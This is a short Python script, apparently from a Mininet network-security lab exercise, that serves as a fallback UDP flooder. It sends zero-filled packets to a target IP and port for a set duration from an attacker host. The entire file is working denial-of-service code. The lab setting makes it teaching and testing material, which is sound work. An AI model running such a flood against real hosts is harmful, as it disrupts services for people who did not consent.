"""E1 — Flooder de respaldo (UDP) en Python puro, sin dependencias.

Se usa si hping3 no está instalado. Genera un flood UDP hacia la víctima desde
un host de Mininet. Corre con el Python del sistema en el namespace del atacante.

Uso: python3 e1/flood.py <ip_destino> <puerto> <duracion_s> [payload_bytes]
"""
import socket
import sys
import time

destino = sys.argv[1]
puerto = int(sys.argv[2])
duracion = float(sys.argv[3])
tam = int(sys.argv[4]) if len(sys.argv) > 4 else 64

s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
carga = b"\x00" * tam
t_fin = time.monotonic() + duracion
enviados = 0
while time.monotonic() < t_fin:
    try:
        s.sendto(carga, (destino, puerto))
        enviados += 1
    except OSError:
        pass
print(f"flood UDP terminado: {enviados:,} paquetes a {destino}:{puerto}")
